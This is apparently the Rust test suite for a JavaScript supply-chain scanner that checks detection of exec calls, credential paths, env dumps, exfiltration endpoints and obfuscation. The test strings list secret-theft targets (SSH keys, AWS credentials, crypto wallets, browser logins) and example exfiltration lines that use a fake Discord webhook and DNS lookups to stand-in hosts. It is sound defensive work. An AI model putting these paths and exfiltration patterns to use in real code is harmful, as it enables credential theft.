//! Tests of the JavaScript/TypeScript analyzer (`JsAnalyzer`), driven through `analyze()` with a
//! hand-built `ScannedFile` / `ScanContext`. The fixtures under `tests/fixtures/js_*` keep their
//! code inside comments, so they are inert.

use prebuild_guard::analyze::js::{self, JsAnalyzer};
use prebuild_guard::model::{
    Analyzer, FileKind, Finding, Origin, ScanContext, ScannedFile, Severity,
};

fn fixture(rel: &str) -> String {
    let path = format!("{}/tests/fixtures/{rel}", env!("CARGO_MANIFEST_DIR"));
    std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("cannot read {path}: {e}"))
}

fn ctx_with(lifecycle: &[&str]) -> ScanContext {
    ScanContext {
        root: ".".into(),
        origin: Origin::Repository,
        proc_macro_dirs: Vec::new(),
        lifecycle_script_targets: lifecycle.iter().map(|s| s.to_string()).collect(),
    }
}

fn kind_of(rel_path: &str) -> FileKind {
    if rel_path.ends_with(".ts") {
        FileKind::TypeScript
    } else {
        FileKind::JavaScript
    }
}

fn run_text(rel_path: &str, text: &str, ctx: &ScanContext) -> Vec<Finding> {
    let file = ScannedFile {
        rel_path,
        kind: kind_of(rel_path),
        text: Some(text),
        bytes: text.as_bytes(),
    };
    assert!(
        JsAnalyzer.applies_to(&file, ctx),
        "analyzer must apply to {rel_path}"
    );
    JsAnalyzer.analyze(&file, ctx)
}

/// Analyze fixture `rel` under the path `rel_path` (no lifecycle targets).
fn run(rel: &str, rel_path: &str) -> Vec<Finding> {
    run_text(rel_path, &fixture(rel), &ctx_with(&[]))
}

fn ids(findings: &[Finding]) -> Vec<(String, Severity)> {
    findings
        .iter()
        .map(|f| (f.rule_id.clone(), f.severity))
        .collect()
}

fn one<'a>(findings: &'a [Finding], id: &str) -> &'a Finding {
    let hits: Vec<_> = findings.iter().filter(|f| f.rule_id == id).collect();
    assert_eq!(hits.len(), 1, "expected one {id}, got {:?}", ids(findings));
    hits[0]
}

fn none(findings: &[Finding], id: &str) {
    assert!(
        findings.iter().all(|f| f.rule_id != id),
        "unexpected {id}: {:?}",
        ids(findings)
    );
}

#[test]
fn child_process_exec_is_medium() {
    let f = run("js_child_process/index.js", "index.js");
    let cp = one(&f, "PG-JS-001");
    assert_eq!(cp.severity, Severity::Medium);
    assert_eq!(cp.location.path, "index.js");
    assert_eq!(cp.location.line, Some(4));
    assert_eq!(cp.location.column, Some(1));
    assert!(cp.snippet.as_deref().unwrap().contains("execSync"));
    assert_eq!(f.len(), 1, "{:?}", ids(&f));
}

#[test]
fn child_process_esm_import_is_detected() {
    let f = run("js_child_process/esm.mjs", "esm.mjs");
    assert_eq!(one(&f, "PG-JS-001").severity, Severity::Medium);
}

#[test]
fn exec_without_child_process_is_ignored() {
    let f = run_text(
        "a.js",
        "const m = /x(\\d+)/.exec(s);\nspawn('x');\n",
        &ctx_with(&[]),
    );
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn lifecycle_script_raises_severity_by_one_level() {
    let text = fixture("js_child_process/index.js");
    let f = run_text(
        "scripts/install.js",
        &text,
        &ctx_with(&["scripts/install.js"]),
    );
    let cp = one(&f, "PG-JS-001");
    assert_eq!(cp.severity, Severity::High);
    assert!(cp.message.contains("lifecycle"), "{}", cp.message);
    // A "./"-prefixed target names the same file.
    let f = run_text(
        "scripts/install.js",
        &text,
        &ctx_with(&["./scripts/install.js"]),
    );
    assert_eq!(one(&f, "PG-JS-001").severity, Severity::High);
    // Another file is not raised.
    let f = run_text("lib/other.js", &text, &ctx_with(&["scripts/install.js"]));
    assert_eq!(one(&f, "PG-JS-001").severity, Severity::Medium);
}

#[test]
fn home_dir_plus_key_path_is_high() {
    let f = run("js_home_key/steal.js", "steal.js");
    let home = one(&f, "PG-JS-010");
    assert_eq!(home.severity, Severity::High);
    assert_eq!(home.location.line, Some(5));
    assert!(home.message.contains(".config/solana") || home.message.contains("id.json"));
    none(&f, "PG-JS-100");
}

#[test]
fn home_dir_with_other_key_paths() {
    for (path, needle) in [
        ("'.ssh', 'id_rsa'", ".ssh"),
        ("'.aws/credentials'", ".aws"),
        ("'.sui', 'sui_config', 'sui.keystore'", "sui"),
        (
            "'Library/Application Support/Google/Chrome/Default/Login Data'",
            "Login Data",
        ),
        ("'nkbihfbeogaeaoehlefnkodbefgpgknn'", "MetaMask"),
    ] {
        let text = format!("const p = require('path').join(process.env.HOME, {path});\n");
        let f = run_text("a.js", &text, &ctx_with(&[]));
        let home = one(&f, "PG-JS-010");
        assert_eq!(home.severity, Severity::High, "{path}");
        assert!(home.message.contains(needle), "{path}: {}", home.message);
    }
}

#[test]
fn weak_paths_need_the_home_dir_on_the_same_line() {
    let near = "const p = path.join(os.homedir(), '.env');\n";
    assert_eq!(
        one(&run_text("a.js", near, &ctx_with(&[])), "PG-JS-010").severity,
        Severity::High
    );
    let far = "const home = os.homedir();\nconst local = path.resolve(process.cwd(), '.env');\n";
    let f = run_text("a.js", far, &ctx_with(&[]));
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn read_file_of_key_path_is_high() {
    let f = run("js_read_key/read.js", "read.js");
    let read = one(&f, "PG-JS-011");
    assert_eq!(read.severity, Severity::High);
    assert_eq!(read.location.line, Some(4));
    assert!(read.message.contains(".env"), "{}", read.message);
    let f = run_text(
        "a.js",
        "fs.readFileSync(configFile, 'utf8');\n",
        &ctx_with(&[]),
    );
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn env_dump_is_medium() {
    let f = run("js_env_dump/dump.js", "dump.js");
    let env = one(&f, "PG-JS-020");
    assert_eq!(env.severity, Severity::Medium);
    assert_eq!(env.location.line, Some(3));
    for text in ["Object.keys(process.env)", "Object.entries( process.env )"] {
        let f = run_text("a.js", text, &ctx_with(&[]));
        assert_eq!(one(&f, "PG-JS-020").severity, Severity::Medium, "{text}");
    }
    let f = run_text("a.js", "const port = process.env.PORT;", &ctx_with(&[]));
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn generic_network_sink_is_low() {
    let f = run("js_network/client.ts", "client.ts");
    let net = one(&f, "PG-JS-030");
    assert_eq!(net.severity, Severity::Low);
    assert_eq!(net.location.line, Some(4));
    for text in [
        "https.request(opts)",
        "http.request(opts)",
        "const axios = require('axios');",
        "new XMLHttpRequest()",
        "const nodemailer = require('nodemailer');",
        "host: 'smtp.gmail.com'",
    ] {
        let f = run_text("a.js", text, &ctx_with(&[]));
        assert_eq!(one(&f, "PG-JS-030").severity, Severity::Low, "{text}");
    }
}

#[test]
fn exfiltration_endpoints_are_high() {
    let f = run("js_exfil_endpoint/hook.js", "hook.js");
    let ex = one(&f, "PG-JS-031");
    assert_eq!(ex.severity, Severity::High);
    assert_eq!(ex.location.line, Some(3));
    for text in [
        "const u = 'https://discord.com/api/webhooks/1/FAKE';",
        "dns.lookup(encoded + '.exfil.example.invalid', cb);",
        "dns.resolve(`${chunk}.exfil.example.invalid`, cb);",
    ] {
        let f = run_text("a.js", text, &ctx_with(&[]));
        assert_eq!(one(&f, "PG-JS-031").severity, Severity::High, "{text}");
    }
    let f = run_text(
        "a.js",
        "dns.lookup('registry.example.invalid', cb);",
        &ctx_with(&[]),
    );
    none(&f, "PG-JS-031");
}

#[test]
fn obfuscator_markers_are_medium() {
    let f = run("js_obfuscated/packed.js", "packed.js");
    let obf = one(&f, "PG-JS-040");
    assert_eq!(obf.severity, Severity::Medium);
    assert_eq!(obf.location.line, Some(3));

    let hex_run = format!("var s = \"{}\";", "\\x41".repeat(24));
    assert_eq!(
        one(&run_text("a.js", &hex_run, &ctx_with(&[])), "PG-JS-040").severity,
        Severity::Medium
    );

    let chain = "var s = String.fromCharCode(104)+String.fromCharCode(105)+String.fromCharCode(33)+String.fromCharCode(33);";
    assert_eq!(
        one(&run_text("a.js", chain, &ctx_with(&[])), "PG-JS-040").severity,
        Severity::Medium
    );

    let many_args = "var s = String.fromCharCode(104, 101, 108, 108, 111, 32, 119, 111, 114, 108);";
    assert_eq!(
        one(&run_text("a.js", many_args, &ctx_with(&[])), "PG-JS-040").severity,
        Severity::Medium
    );

    let few = "var a = _0x1a2b + _0x1a2c; var c = String.fromCharCode(65);";
    assert!(run_text("a.js", few, &ctx_with(&[])).is_empty());
}

#[test]
fn secret_read_plus_network_in_lifecycle_script_is_critical() {
    let text = fixture("js_exfil_combo/scripts/postinstall.js");
    let ctx = ctx_with(&["scripts/postinstall.js"]);
    let f = run_text("scripts/postinstall.js", &text, &ctx);
    let combo = one(&f, "PG-JS-100");
    assert_eq!(combo.severity, Severity::Critical);
    assert_eq!(combo.location.line, Some(7));
    // The single detections are raised by one level in a lifecycle script.
    assert_eq!(one(&f, "PG-JS-010").severity, Severity::Critical);
    assert_eq!(one(&f, "PG-JS-011").severity, Severity::Critical);
    assert_eq!(one(&f, "PG-JS-030").severity, Severity::Medium);

    // Outside a lifecycle script the combination is still Critical.
    let f = run_text("lib/x.js", &text, &ctx_with(&[]));
    assert_eq!(one(&f, "PG-JS-100").severity, Severity::Critical);
    assert_eq!(one(&f, "PG-JS-010").severity, Severity::High);
}

#[test]
fn benign_module_gives_only_low() {
    let f = run("js_benign/app.js", "app.js");
    assert_eq!(one(&f, "PG-JS-030").severity, Severity::Low);
    assert_eq!(f.len(), 1, "{:?}", ids(&f));
}

#[test]
fn applies_to_js_and_ts_text_only() {
    let ctx = ctx_with(&[]);
    for (path, kind, applies) in [
        ("a.js", FileKind::JavaScript, true),
        ("a.cjs", FileKind::JavaScript, true),
        ("a.mjs", FileKind::JavaScript, true),
        ("a.ts", FileKind::TypeScript, true),
        ("a.cjs", FileKind::Text, true),
        ("a.rs", FileKind::RustSource, false),
        ("package.json", FileKind::PackageJson, false),
    ] {
        let file = ScannedFile {
            rel_path: path,
            kind,
            text: Some("x"),
            bytes: b"x",
        };
        assert_eq!(JsAnalyzer.applies_to(&file, &ctx), applies, "{path}");
    }
    let binary = ScannedFile {
        rel_path: "a.js",
        kind: FileKind::JavaScript,
        text: None,
        bytes: b"\0",
    };
    assert!(!JsAnalyzer.applies_to(&binary, &ctx));
    assert!(JsAnalyzer.analyze(&binary, &ctx).is_empty());
}

#[test]
fn rules_list_every_emitted_id() {
    let metas = js::rules();
    let listed: Vec<_> = metas.iter().map(|m| m.id.as_str()).collect();
    for id in [
        "PG-JS-001",
        "PG-JS-010",
        "PG-JS-011",
        "PG-JS-020",
        "PG-JS-030",
        "PG-JS-031",
        "PG-JS-040",
        "PG-JS-100",
    ] {
        assert!(listed.contains(&id), "{id} missing from rules()");
    }
    assert_eq!(listed.len(), 8);
}
